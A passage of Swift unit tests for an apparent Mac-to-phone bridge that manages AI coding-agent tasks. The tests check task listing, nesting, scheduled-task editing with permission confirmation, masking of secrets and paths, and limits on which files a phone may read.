        XCTAssertFalse(summary.contains("sk-live-9f8e7d6c"), "A secret never reaches a lock screen")
        XCTAssertEqual(snapshot.projects.count, 1)
        XCTAssertFalse(RemoteJSON.string(snapshot.projects).contains("/tmp"), "No folder paths leave the Mac")
        // The same definition as the Dock badge.
        XCTAssertEqual(snapshot.tasks.filter { $0.attention == .waiting || $0.attention == .unread }.count,
                       model.attentionBadgeCount)

        let signals = SignalRecorder()
        bridge.setChangeHandler { change in signals.record(change) }
        let conversation = try XCTUnwrap(bridge.conversation(of: waiting.id.uuidString))
        let lastItems = try XCTUnwrap(conversation.turns.last?.items)
        XCTAssertEqual(lastItems.dropLast().last?.options, ["allowOnce", "deny"])
        // The composer's queue chip, as a queued message at the end of the conversation.
        XCTAssertEqual(lastItems.last?.id, "queued:\(queued.id.uuidString)")
        XCTAssertEqual(lastItems.last?.queued, true)
        XCTAssertEqual(lastItems.last?.text, "Then update the changelog")
        XCTAssertEqual(lastItems.last?.options, ["sendNow", "stopAndSend", "remove", "edit"], "The chip's actions (§15.15, §15.33)")
        XCTAssertNil(bridge.conversation(of: UUID().uuidString))
        XCTAssertNotNil(snapshot.followUp, "A Mac that takes §15.13–§15.18 always says what Return does")
        XCTAssertEqual(snapshot.tasks.map(\.steers), [true, true, true])
        XCTAssertEqual(snapshot.tasks.map(\.acceptsImages), [true, true, true])

        // A tab the agent handed to the person is a wait on the phone, with the bar's two answers (§15.18). The tab's own
        // wait has already marked the task waiting, as the browser host tells it before the handoff is recorded.
        func showWait(_ wait: BrowserTaskWait?) {
            model.browserWaits[child.id] = wait
            model.refreshAttentionDetail(for: child.id)
        }
        showWait(BrowserTaskWait(wait: BrowserPersonWait(kind: .handoff, id: "handoff-1"), tabKey: UUID(), site: nil))
        model.browserHandoffWaits[child.id] = [BrowserHandoffWait(notice: "yardlet-handoff-1", tabKey: nil,
                                                                  reason: "Sign in to GitHub")]
        try await waitUntil { bridge.snapshot().tasks.first { $0.id == child.id.uuidString }?.attention == .waiting }
        let handedOver = try XCTUnwrap(bridge.snapshot().tasks.first { $0.id == child.id.uuidString })
        XCTAssertEqual(handedOver.pendingKind, "browserHandoff")
        XCTAssertEqual(handedOver.pendingSummary, "Sign in to GitHub")
        XCTAssertEqual(bridge.snapshot().newestRequestIDs[child.id.uuidString], "yardlet-handoff-1")
        let handoff = try XCTUnwrap(bridge.conversation(of: child.id.uuidString)?.turns.last?.items.last)
        XCTAssertEqual(handoff.requestKind, "browserHandoff")
        XCTAssertEqual(handoff.options, ["done", "decline"])
        let gone = await bridge.perform(.answerHandoff(taskID: child.id.uuidString, requestID: "yardlet-handoff-1", answer: .done))
        XCTAssertEqual(gone?.code, .requestNotFound, "No tab, nothing to answer")
        model.browserHandoffWaits[child.id] = nil
        // Whatever else a tab waits on from the person tells the phone what it is, in the Mac notification's words.
        let prompt = BrowserTaskWait(wait: BrowserPersonWait(kind: .permission, id: "permission-3"), tabKey: UUID(),
                                     site: "github.com")
        showWait(prompt)
        try await waitUntil { bridge.snapshot().tasks.first { $0.id == child.id.uuidString }?.pendingKind == nil }
        let asking = try XCTUnwrap(bridge.snapshot().tasks.first { $0.id == child.id.uuidString })
        XCTAssertEqual(asking.attention, .waiting)
        XCTAssertNil(asking.pendingKind)
        XCTAssertNil(asking.pendingRequest, "Nothing to allow or answer from the phone's request card")
        XCTAssertEqual(asking.pendingSummary, L10n.format("%@ asks for a permission", "github.com"))
        XCTAssertEqual(bridge.snapshot().newestRequestIDs[child.id.uuidString], AppModel.notice(prompt))
        showWait(nil)

        let removed = await bridge.perform(.actOnQueued(taskID: waiting.id.uuidString, itemID: "queued:\(queued.id.uuidString)",
                                                        action: .remove))
        XCTAssertNil(removed)
        try await waitUntil { model.followUps.queue(for: waiting.id).isEmpty }

        // Marking read is the window's own call, and the change is told.
        let error = await bridge.perform(.markRead(taskID: unread.id.uuidString))
        XCTAssertNil(error)
        XCTAssertEqual(model.store.sessions.first { $0.id == unread.id }?.hasUnreadUpdate, false)
        try await waitUntil { signals.changes.contains(.tasks) }
        XCTAssertEqual(bridge.snapshot().tasks.first { $0.id == unread.id.uuidString }?.attention, .idle)

        // A task moved in the Mac's sidebar is nested where it was moved to on the phone too.
        func parent(of task: SessionRecord) -> String? {
            bridge.snapshot().tasks.first { $0.id == task.id.uuidString }?.parentTaskId
        }
        await model.nest(child.id, under: waiting.id)
        try await waitUntil { parent(of: child) == waiting.id.uuidString }
        await model.nest(waiting.id, under: unread.id)
        try await waitUntil { parent(of: waiting) == unread.id.uuidString }
        XCTAssertEqual(parent(of: child), waiting.id.uuidString, "The tasks under it go with it")
        await model.detachFromParent(try XCTUnwrap(model.store.sessions.first { $0.id == waiting.id }))
        try await waitUntil { parent(of: waiting) == nil }
        await model.shutdown()
    }

    /// With no project and no chat, the phone still lists Chats, so its New task has somewhere to start;
    /// once a project is listed, an empty Chats is left out as before.
    func testTheSnapshotOffersChatsWhenNoProjectIsListed() {
        func snapshot(_ groups: [WorkspaceGroup]) -> RemoteSnapshot {
            RemoteTaskProjection.snapshot(groups: groups, chats: [], pinnedIDs: [], nestingParents: [:], details: [:],
                                          shellBusy: [])
        }
        let empty = snapshot([])
        XCTAssertEqual(empty.projects.map(\.id), [RemoteTaskProjection.chatsProjectID])
        XCTAssertEqual(empty.projects.first?.canCreateTask, true)
        let website = Project(name: "Website", primaryRoot: URL(filePath: "/tmp/remote-bridge-website"))
        XCTAssertEqual(snapshot([WorkspaceGroup(workspaceURL: website.primaryRoot, sessions: [], project: website)])
            .projects.map(\.id), [website.id.uuidString])
    }

    /// The phone nests by `parentTaskId` alone, so it carries the task the Mac's sidebar draws each task
    /// under: none for a task whose parent is in another list, pinned apart or in a split view, the
    /// nearest listed task past an archived parent, and below the sidebar's deepest level the task its
    /// own parent sits under.
    func testTasksNestOnThePhoneWhereTheSidebarNestsThem() async throws {
        let folder = URL(filePath: "/tmp/remote-bridge-nesting/app", directoryHint: .isDirectory)
        let otherFolder = URL(filePath: "/tmp/remote-bridge-nesting/site", directoryHint: .isDirectory)
        var minutes = 0.0
        func task(_ title: String, in place: URL = folder, under parent: SessionRecord? = nil,
                  pinned: Bool = false) -> SessionRecord {
            minutes += 1
            return SessionRecord(harness: .claudeCode, workspaceURL: place, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: title, updatedAt: Date(timeIntervalSince1970: 1_000_000 - minutes * 60),
                                 isPinned: pinned, parentTaskID: parent?.id)
        }
        let top = task("Plan the release")
        let child = task("Write the notes", under: top)
        let grandchild = task("Check the links", under: child)
        let greatGrandchild = task("Fix one link", under: grandchild)
        let elsewhere = task("Update the site", in: otherFolder, under: top)
        let pinned = task("Pinned work", pinned: true)
        let underPinned = task("From pinned work", under: pinned)
        let left = task("Left pane")
        let right = task("Right pane")
        let underSplit = task("From the left pane", under: left)
        let archived = task("Archived step", under: top)
        let underArchived = task("After the archived step", under: archived)
        let model = try Self.model(
            sessions: [top, child, grandchild, greatGrandchild, elsewhere, pinned, underPinned, left, right, underSplit,
                       underArchived],
            transcripts: [:], archived: [archived])
        try await model.store.loadArchivedSessions()
        model.splits.activate(.session(left.id))
        model.splits.split(.right, placing: right.id)

        let parents = Dictionary(uniqueKeysWithValues: AppModelRemoteBridge(model: model).snapshot().tasks.map {
            ($0.id, $0.parentTaskId)
        })
        func parent(of task: SessionRecord) -> String?? { parents[task.id.uuidString] }
        XCTAssertEqual(parent(of: child), top.id.uuidString)
        XCTAssertEqual(parent(of: grandchild), child.id.uuidString)
        XCTAssertEqual(parent(of: greatGrandchild), child.id.uuidString,
                       "Past the deepest level it sits beside its parent, as the sidebar draws it")
        XCTAssertEqual(parent(of: elsewhere), .some(nil), "Another project's list shows it at its top")
        XCTAssertEqual(parent(of: underPinned), .some(nil), "Pinned is a list of its own")
        XCTAssertEqual(parent(of: underSplit), .some(nil), "A split view nests nothing")
        XCTAssertEqual(parent(of: underArchived), top.id.uuidString, "The nearest listed task past an archived one")
        XCTAssertEqual(parent(of: top), .some(nil))
        await model.shutdown()
    }

    // MARK: - Scheduled tasks (§15.21)

    func testRemoteScheduleEditsKeepHostAuthorityAndRequireConfirmation() async throws {
        let now = Date(timeIntervalSince1970: 1_900_000_000)
        let originalPath = "/tmp/host-private-folder"
        var original = ScheduledTask(name: "Original", prompt: "TOKEN=private-value Read /tmp/other-private-file",
            trigger: .daily(.init(hour: 9, minute: 0)),
            destination: ScheduleDestination(harness: .claudeCode, accountID: "host-account", workspacePath: originalPath),
            createdAt: now)
        original.state.runs = [.init(at: now, trigger: .manual, outcome: .failed, failure: "SECRET=value /tmp/account-home")]
        original.state.runs[0].account = AccountAssignment(
            choice: AccountChoice(harness: .claudeCode, connection: nil, snapshot: nil, knownLabel: "Work"),
            origin: .automatic,
            replacing: AccountChoice(harness: .claudeCode, connection: nil, snapshot: nil, knownLabel: "Personal"))
        let model = try Self.model(sessions: [], transcripts: [:], schedules: [original])
        // Existing schedules keep their harness even if its executable temporarily disappears.
        model.runtimeSelections.select(URL(filePath: "/missing-schedule-runtime"), for: .claudeCode)
        model.scheduledTasks.now = { now }
        // A hidden project's schedule reads like one in an unregistered folder and keeps its place when saved back.
        let hiddenProject = model.projects.ensureProject(forRoot: URL(filePath: originalPath))
        model.projects.hide(hiddenProject.id)
        original.destination.projectID = hiddenProject.id
        model.scheduledTasks.update(original)
        let connections = ProviderConnectionStore()
        let selected = try connections.add(name: "Selected account", harness: .claudeCode, home: URL(filePath: "/tmp/selected-schedule-account"))
        connections.selection[.claudeCode] = selected.id
        XCTAssertEqual(AppModelRemoteBridge.scheduleConnection(accountID: nil, harness: .claudeCode, connections: connections), selected)
        XCTAssertNil(AppModelRemoteBridge.scheduleConnection(accountID: AccountChoice.nativeID(for: .claudeCode), harness: .claudeCode, connections: connections))
        XCTAssertNil(AppModelRemoteBridge.scheduleConnection(accountID: "removed-account", harness: .claudeCode, connections: connections))
        let bridge = AppModelRemoteBridge(model: model)
        let options = try await bridge.scheduledTaskOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.claudeCode.rawValue, settings: [:], scheduleID: original.id.uuidString).get()
        XCTAssertEqual(options.harness.harness, HarnessKind.claudeCode.rawValue)
        let list = try await bridge.scheduledTasks().get()
        let data = try XCTUnwrap(list.first?.definition)
        let text = String(decoding: data, as: UTF8.self)
        XCTAssertFalse(text.contains("private-value") || text.contains(originalPath) || text.contains("account-home"))
        XCTAssertNil(list.first?.projectName)
        var supplied = try JSONDecoder().decode(ScheduledTask.self, from: data)
        XCTAssertEqual(supplied.state.runs.count, original.state.runs.count)
        XCTAssertEqual(supplied.state.runs.first?.account?.switchLine, original.state.runs.first?.account?.switchLine)
        XCTAssertNil(supplied.destination.accountID)
        XCTAssertEqual(supplied.destination.workspacePath, "yardlet-host-folder")
        XCTAssertNil(supplied.destination.projectID)
        supplied.name = "Edited"
        supplied.id = UUID()
        supplied.destination.accountID = "forged-account"
        supplied.state.runs = []
        supplied.origin = .init(app: .claudeApp, sourceID: "/tmp/forged-source")
        supplied.isEnabled = false
        let forgedAccount = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: [:], confirmed: false)
        guard case let .failure(accountError) = forgedAccount else { return XCTFail("An unlisted account was accepted") }
        XCTAssertEqual(accountError.code, .notAllowed)
        supplied.destination.accountID = nil
        let saved = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: [:], confirmed: false).get()
        XCTAssertEqual(saved, original.id.uuidString)
        let actual = try XCTUnwrap(model.scheduledTasks.schedule(id: original.id))
        XCTAssertEqual(actual.name, "Edited")
        XCTAssertEqual(actual.prompt, original.prompt, "An unchanged masked prompt preserves the host's full instructions")
        XCTAssertEqual(actual.destination.workspacePath, originalPath)
        XCTAssertEqual(actual.destination.projectID, hiddenProject.id)
        XCTAssertEqual(actual.destination.accountID, "host-account")
        XCTAssertEqual(actual.state.runs, original.state.runs)
        XCTAssertEqual(actual.isEnabled, original.isEnabled)
        XCTAssertNil(actual.origin)
        let elevated = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: ["permissionMode": "bypassPermissions"], confirmed: false)
        guard case let .failure(error) = elevated else { return XCTFail("Unconfirmed elevated permissions saved") }
        XCTAssertEqual(error.code, .notAllowed)
        _ = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: ["permissionMode": "bypassPermissions"], confirmed: true).get()
        XCTAssertEqual(model.scheduledTasks.schedule(id: original.id)?.destination.modelChoice?.permissionMode, "bypassPermissions")
        let selectable = try model.connections.add(name: "Schedule account", harness: .claudeCode,
            home: URL(filePath: "/tmp/remote-schedule-account-private-home"))
        let accountOptions = try await bridge.scheduledTaskOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.claudeCode.rawValue, settings: [:], scheduleID: original.id.uuidString, accountID: selectable.id).get()
        XCTAssertEqual(accountOptions.scheduleAccountID, selectable.id)
        XCTAssertEqual(accountOptions.scheduleAccounts?.first { $0.id == selectable.id }?.name, selectable.name)
        let accountWire = String(decoding: try JSONEncoder().encode(accountOptions.scheduleAccounts), as: UTF8.self)
        XCTAssertFalse(accountWire.contains("homePath") || accountWire.contains("private-home"))
        let unknownAccount = await bridge.scheduledTaskOptions(projectID: RemoteTaskProjection.chatsProjectID,
            harness: HarnessKind.claudeCode.rawValue, settings: [:], scheduleID: original.id.uuidString, accountID: "unlisted-account")
        guard case let .failure(optionError) = unknownAccount else { return XCTFail("An unlisted account's catalogs were offered") }
        XCTAssertEqual(optionError.code, .notAllowed)
        supplied.destination.accountID = selectable.id
        _ = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: [:], confirmed: false).get()
        XCTAssertEqual(model.scheduledTasks.schedule(id: original.id)?.destination.accountID, selectable.id)
        XCTAssertNil(model.scheduledTasks.schedule(id: original.id)?.destination.modelChoice, "Changing accounts resets the previous account's picks")
        supplied.destination.projectID = UUID()
        let invalidProject = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: [:], confirmed: true)
        guard case let .failure(projectError) = invalidProject else { return XCTFail("Unknown project accepted") }
        XCTAssertEqual(projectError.code, .notFound)
        supplied.destination.mode = .continueTask
        supplied.destination.targetTaskID = UUID()
        let invalidTask = try await bridge.saveScheduledTask(scheduleID: original.id.uuidString, definition: JSONEncoder().encode(supplied),
            settings: [:], confirmed: true)
        guard case let .failure(taskError) = invalidTask else { return XCTFail("Unknown task accepted") }
        XCTAssertEqual(taskError.code, .notFound)
        let refusedDelete = await bridge.deleteScheduledTasks(scheduleIDs: [original.id.uuidString], completedOnly: false, confirmed: false)
        XCTAssertEqual(refusedDelete?.code, .notAllowed)
        let completedDelete = await bridge.deleteScheduledTasks(scheduleIDs: [original.id.uuidString], completedOnly: true, confirmed: true)
        XCTAssertNil(completedDelete)
        XCTAssertNotNil(model.scheduledTasks.schedule(id: original.id), "Delete All preserves schedules that are no longer finished")
        let deleted = await bridge.deleteScheduledTasks(scheduleIDs: [original.id.uuidString], completedOnly: false, confirmed: true)
        XCTAssertNil(deleted)
        XCTAssertNil(model.scheduledTasks.schedule(id: original.id))
        await model.shutdown()
    }

    func testScheduledTasksAreTheMacsListAndActThroughItsMenu() async throws {
        let now = Date(timeIntervalSince1970: 1_792_158_000)
        let folder = URL(filePath: "/tmp/remote-bridge-schedules", directoryHint: .isDirectory)
        let working = SessionRecord(harness: .codex, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/codex"),
                                    title: "Morning check", status: .running, updatedAt: now)
        let idle = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Weekly sync", status: .completed, updatedAt: now.addingTimeInterval(-60),
                                 completionState: .completed)
        func run(_ outcome: ScheduledTaskRun.Outcome, hoursAgo: Double, task: UUID? = nil,
                 skip: ScheduledTaskRun.SkipReason? = nil, failure: String? = nil) -> ScheduledTaskRun {
            ScheduledTaskRun(at: now.addingTimeInterval(-hoursAgo * 3_600), trigger: .scheduled, outcome: outcome,
                             skipReason: skip, failure: failure, taskID: task)
        }
        // Made now, so no slot before it is due and each one's next run is its next slot.
        let created = now
        // Enabled, and the task its last run started still works.
        var morning = ScheduledTask(name: "Morning check", prompt: "Check the inbox", trigger: .daily(ScheduleTime(hour: 9, minute: 0)),
                                    destination: ScheduleDestination(harness: .codex, workspacePath: "/tmp/remote-schedules/acme-web"),
                                    createdAt: created)
        morning.state.runs = [run(.started, hoursAgo: 1, task: working.id)]
        // Paused; it continues a task, and its last run was skipped while that task was busy.
        var weekly = ScheduledTask(name: "Weekly sync", prompt: "Sync", trigger: .weekly(days: [.monday], time: ScheduleTime(hour: 10, minute: 0)),
                                   destination: ScheduleDestination(mode: .continueTask, harness: .claudeCode, targetTaskID: idle.id),
                                   isEnabled: false, createdAt: created)
        weekly.state.runs = [run(.skipped, hoursAgo: 2, skip: .targetBusy), run(.started, hoursAgo: 26, task: idle.id)]
        // Turned itself off after failed starts; a repeating schedule resumes.
        var screenshots = ScheduledTask(name: "Nightly screenshots", prompt: "Shoot", trigger: .daily(ScheduleTime(hour: 2, minute: 0)),
                                        destination: ScheduleDestination(harness: .claudeCode, workspacePath: "/tmp/remote-schedules/acme-web"),
                                        isEnabled: false, createdAt: created)
        // It starts its tasks in Bypass permissions.
        screenshots.destination.modelChoice = NewTaskModelChoice(model: nil, permissionMode: ClaudePermissionMode.bypassPermissions)
        screenshots.state.stopReason = .repeatedFailures
        screenshots.state.consecutiveFailures = 3
        screenshots.state.runs = [run(.failed, hoursAgo: 3, failure: "No simulator")]
        // A one-off chat that ran, whose task is no longer in the sidebar.
        var reminder = ScheduledTask(name: "Reminder", prompt: "Remind me", trigger: .once(now.addingTimeInterval(-86_400)),
                                     destination: ScheduleDestination(harness: .claudeCode), isEnabled: false, createdAt: created)
        reminder.state.stopReason = .finished
        reminder.state.runs = [run(.started, hoursAgo: 24, task: UUID())]

        let model = try Self.model(sessions: [working, idle], transcripts: [:], schedules: [morning, weekly, screenshots, reminder])
        let center = model.scheduledTasks
        center.now = { now }
        let bridge = AppModelRemoteBridge(model: model)
        XCTAssertTrue(bridge.snapshot().scheduledTasks)
        let listed = try await bridge.scheduledTasks().get()
        // The Mac's list order: what will run, then what is off (here as old, so by name), then the one-offs that ran.
        let order = [morning, screenshots, weekly, reminder]
        XCTAssertEqual(listed.map(\.id), order.map(\.id.uuidString), "The Mac's list order")
        // The Mac's own words, in its language.
        for (remote, schedule) in zip(listed, order) {
            let nextRun = center.nextRun(of: schedule)
            XCTAssertEqual(remote.when, ScheduleText.summary(schedule.trigger, calendar: center.calendar(), now: now))
            XCTAssertEqual(remote.status, ScheduleText.status(schedule, nextRun: nextRun, isStarting: false, now: now,
                                                              calendar: center.calendar()))
            XCTAssertEqual(remote.nextRunAt, nextRun.map(RemoteJSON.milliseconds))
            XCTAssertEqual(remote.lastRun?.line, schedule.state.runs.first.map { ScheduleText.latestRun($0, now: now, calendar: center.calendar()) })
            XCTAssertEqual(remote.lastRun?.at, schedule.state.runs.first.map { RemoteJSON.milliseconds($0.at) })
        }
        XCTAssertTrue(listed[0].enabled)
        XCTAssertTrue(listed[0].running, "The task its last run started works")
        XCTAssertNotNil(listed[0].nextRunAt)
        XCTAssertNil(listed[0].canResume)
        XCTAssertEqual(listed[0].projectName, "acme-web", "A folder outside any project, as the sidebar names it")
        XCTAssertEqual(listed[0].harnessName, "Codex")
        XCTAssertEqual(listed[0].lastRun?.outcome, .started)
        XCTAssertEqual(listed[0].lastRun?.taskId, working.id.uuidString)

        XCTAssertFalse(listed[2].enabled)
        XCTAssertEqual(listed[2].status, L10n.string("Paused"))
        XCTAssertNil(listed[2].nextRunAt)
        XCTAssertEqual(listed[2].canResume, true)
        XCTAssertFalse(listed[2].running, "The task its latest started run continued is idle")
        XCTAssertEqual(listed[2].projectName, "remote-bridge-schedules", "The project of the task it continues")
        XCTAssertEqual(listed[2].lastRun?.outcome, .skipped)
        XCTAssertNil(listed[2].lastRun?.taskId)
        XCTAssertEqual(listed[2].lastRun?.line.hasSuffix(ScheduleText.skipReason(.targetBusy)), true)

        XCTAssertEqual(listed[1].canResume, true)
        XCTAssertEqual(listed[1].lastRun?.outcome, .failed)
        XCTAssertEqual(listed[1].lastRun?.line.hasSuffix(ScheduleText.couldNotStart("No simulator")), true)

        XCTAssertNil(listed[3].canResume, "A one-off that ran is edited, not resumed")
        XCTAssertNil(listed[3].projectName, "A chat")
        XCTAssertEqual(listed[3].lastRun?.outcome, .started)
        XCTAssertNil(listed[3].lastRun?.taskId, "Its task is not in the snapshot")
        XCTAssertFalse(listed[3].running)

        // Pause and Resume as the menu offers them; the change is told.
        let signals = SignalRecorder()
        bridge.setChangeHandler { change in signals.record(change) }
        let unknown = await bridge.perform(.runScheduledTask(scheduleID: UUID().uuidString))
        XCTAssertEqual(unknown?.code, .notFound)
        let refused = await bridge.perform(.setScheduledTaskEnabled(scheduleID: reminder.id.uuidString, enabled: true))
        XCTAssertEqual(refused?.code, .notAllowed)
        XCTAssertEqual(center.schedule(id: reminder.id)?.isEnabled, false)
        let resumed = await bridge.perform(.setScheduledTaskEnabled(scheduleID: weekly.id.uuidString, enabled: true))
        XCTAssertNil(resumed)
        XCTAssertEqual(center.schedule(id: weekly.id)?.isEnabled, true)
        // One that starts in Bypass permissions runs or resumes only for a device with its Terminal permission (§15.28).
        let elevatedRun = await bridge.perform(.runScheduledTask(scheduleID: screenshots.id.uuidString))
        XCTAssertEqual(elevatedRun?.reason, .terminal)
        let elevatedResume = await bridge.perform(.setScheduledTaskEnabled(scheduleID: screenshots.id.uuidString, enabled: true))
        XCTAssertEqual(elevatedResume?.reason, .terminal)
        XCTAssertEqual(center.schedule(id: screenshots.id)?.isEnabled, false)
        XCTAssertEqual(center.schedule(id: screenshots.id)?.state.runs.count, 1)
        try await waitUntil { signals.changes.contains(.schedules) }
        let afterResuming = try await bridge.scheduledTasks().get()
        XCTAssertEqual(Array(afterResuming.map(\.id).prefix(2)), [morning, weekly].map(\.id.uuidString),
                       "Resumed, it runs again and joins the ones that run, by next run")
        XCTAssertEqual(afterResuming.dropFirst().first?.enabled, true)

        // Run now while the task of its previous run works is recorded as a skip, as on the Mac.
        let ran = await bridge.perform(.runScheduledTask(scheduleID: morning.id.uuidString))
        XCTAssertNil(ran)
        try await waitUntil { (try? await bridge.scheduledTasks().get().first?.lastRun?.outcome) == .skipped }
        XCTAssertEqual(center.schedule(id: morning.id)?.state.runs.first?.skipReason, .previousRunActive)

        // The run's task finishes: the list follows the task, and masks no schedule's text again.
        let maskings = bridge.scheduleMaskings
        try await model.store.updateSession(id: working.id, status: .completed)
        try await waitUntil { (try? await bridge.scheduledTasks().get().first?.running) == false }
        XCTAssertEqual(bridge.scheduleMaskings, maskings, "A task change rereads the list, not its schedules' prompts")
        let resumedWithTerminal = await bridge.perform(.setScheduledTaskEnabled(scheduleID: screenshots.id.uuidString, enabled: true,
                                                                                mayElevate: true))
        XCTAssertNil(resumedWithTerminal)
        XCTAssertEqual(center.schedule(id: screenshots.id)?.isEnabled, true)
        await model.shutdown()
    }

    // MARK: - Files (§15.22)

    /// What a tool reported making opens from another device, wherever the provider keeps it. The proof is the tool's
    /// own result in the provider's log: a path a message names is no output (it opens as a file the conversation
    /// names), and another tool's `media`, a result for another conversation's folder, a failed call and a log no
    /// subagent record leads to open nothing.
    func testAToolsPictureIsAnOutputAndAPathOnlyNamedIsNot() async throws {
        let made = FileManager.default.temporaryDirectory.appending(path: "remote-tool-files-\(UUID().uuidString)", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: made, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: made) }
        let root = try XCTUnwrap(RemoteFileReader.realPath(made.path(percentEncoded: false)))
        let conversation = "c88eb9e7-0000-4000-8000-000000000001"
        let subagent = "73eeaba8-0000-4000-8000-000000000002"
        let stranger = "aaaaaaaa-0000-4000-8000-000000000003"
        let own = root + "/brain/" + conversation
        func write(_ path: String, _ text: String) throws {
            let url = URL(filePath: path)
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data(text.utf8).write(to: url)
        }
        func log(_ id: String, _ records: [String]) throws {
            try write(root + "/brain/\(id)/.system_generated/logs/transcript_full.jsonl", records.joined(separator: "\n") + "\n")
        }
        func response(_ step: Int, calls: [String], content: String = "") -> String {
            let list = calls.map { #"{"name":"\#($0)","args":{}}"# }.joined(separator: ",")
            return #"{"step_index":\#(step),"type":"PLANNER_RESPONSE","status":"DONE","created_at":"2026-11-07T13:32:46Z","content":"\#(content)","tool_calls":[\#(list)]}"#
        }
        func result(_ step: Int, status: String = "DONE", path: String) -> String {
            #"{"step_index":\#(step),"type":"GENERIC","status":"\#(status)","created_at":"2026-11-07T13:32:53Z","content":"Saved","media":[{"mime_type":"image/jpeg","uri":"file://\#(path)"}]}"#
        }
        let picture = own + "/cozy_orca_desk_1.jpg"
        let renamed = own + "/first_try_2.jpg"
        let named = own + "/named_in_an_answer.jpg"
        let read = own + "/read_by_a_tool.jpg"
        let failed = own + "/failed_3.jpg"
        let log_ = own + "/.system_generated/logs/transcript_full.jsonl"
        let foreign = root + "/brain/\(stranger)/theirs.jpg"
        for path in [picture, renamed, named, read, failed, foreign] { try write(path, "jpeg") }
        try write(own + "/.system_generated/subagents/\(subagent).json", #"{"conversationId":"\#(subagent)"}"#)
        try log(conversation, [
            response(1, calls: ["invoke_subagent"], content: "See file://\(named) and \(log_)"),
            result(3, path: named)
        ])
        try log(subagent, [
            response(1, calls: ["generate_image"]), result(2, path: picture),
            // Each call's result is the step after the response, in call order.
            response(3, calls: ["read_file", "generate_image"]), result(4, path: read), result(5, path: renamed),
            response(6, calls: ["generate_image"]), result(7, status: "ERROR", path: failed),
            response(8, calls: ["generate_image"]), result(9, path: foreign)
        ])
        // A log with the same shape that nothing ties to this conversation.
        try log(stranger, [response(1, calls: ["generate_image"]), result(2, path: named)])

        let folder = URL(filePath: root + "/project", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let session = SessionRecord(harness: .antigravityCLI, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/agy"),
                                    title: "Make a picture", providerSessionID: conversation)
        let answer = TranscriptEntry(createdAt: Date(timeIntervalSince1970: 100), content: .assistant(
            text: "[named](file://\(named)) and [the picture](file://\(picture))", isStreaming: false))
        let model = try Self.model(sessions: [session], transcripts: [session.id: [answer]])
        model.antigravityConversationStore = AntigravityConversationStore(root: URL(filePath: root, directoryHint: .isDirectory))
        let bridge = AppModelRemoteBridge(model: model)
        let id = session.id.uuidString

        let served = try RemoteFileReader.read(picture, offset: 0, in: await bridge.fileScope(taskID: id).get()).get()
        XCTAssertEqual(served.data, Data("jpeg".utf8))
        XCTAssertEqual(served.mediaType, "image/jpeg")
        let scope = try await bridge.fileScope(taskID: id).get()
        XCTAssertEqual(Set(scope.outputs.map(\.lastPathComponent)), ["cozy_orca_desk_1.jpg", "first_try_2.jpg"])
        for path in [read, failed, foreign, log_] {
            guard case let .failure(error) = RemoteFileReader.read(path, offset: 0, in: scope) else {
                return XCTFail("\(path) is no file a tool reported making")
            }
            XCTAssertEqual(error.code, .notFound)
        }
        XCTAssertTrue(scope.named.contains(named), "The answer links it")
        XCTAssertEqual(try RemoteFileReader.read(named, offset: 0, in: scope).get().data, Data("jpeg".utf8))
        let outputs = try await bridge.taskOutputs(taskID: id).get()
        XCTAssertEqual(Set(outputs.map(\.name)), ["cozy_orca_desk_1.jpg", "first_try_2.jpg"])
        XCTAssertEqual(model.generatedFilesBySessionID[session.id]?.count, 2, "The Mac's Outputs card reads the same list")

        // A picture saved between turns, with nothing to tell the Mac, is there the moment a device asks.
        let later = own + "/later_4.jpg"
        try write(later, "later")
        try log(subagent, [response(1, calls: ["generate_image"]), result(2, path: later)])
        let again = try await bridge.fileScope(taskID: id).get()
        XCTAssertEqual(try RemoteFileReader.read(later, offset: 0, in: again).get().data, Data("later".utf8))
    }

    /// A task's outputs are its Outputs card, in its order, and a phone's reads are checked against the folders the task
    /// was given and those outputs.
    func testATasksOutputsAreItsOutputsCardAndItsFoldersAreItsOwn() async throws {
        let folder = URL(filePath: "/tmp/remote-bridge-files", directoryHint: .isDirectory)
        let session = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                    title: "Write the report", additionalRoots: ["/tmp/remote-bridge-files-docs"])
        func written(_ path: String, at seconds: TimeInterval) -> TranscriptEntry {
            TranscriptEntry(createdAt: Date(timeIntervalSince1970: seconds), content: .activity(HarnessActivity(
                id: "write-\(seconds)", kind: "Write", title: "Write", diff: HarnessActivityDiff(path: path, newText: "x")),
                state: .completed))
        }
        // A source file it wrote inside its folder is a change, not an output.
        let entries = [written("/tmp/elsewhere/summary.pdf", at: 100), written("docs/chart.png", at: 200),
                       written("Sources/Parser.swift", at: 300)]
        let model = try Self.model(sessions: [session], transcripts: [session.id: entries])
        let bridge = AppModelRemoteBridge(model: model)
        XCTAssertTrue(bridge.snapshot().taskFiles)
        let card = SessionRailContent.outputs(entries: entries, codexChanges: [], workspaceURL: folder)
        let outputs = try await bridge.taskOutputs(taskID: session.id.uuidString).get()
        XCTAssertEqual(outputs.map(\.path), card.map { $0.url.path(percentEncoded: false) })
        XCTAssertEqual(outputs.map(\.name), ["chart.png", "summary.pdf"])
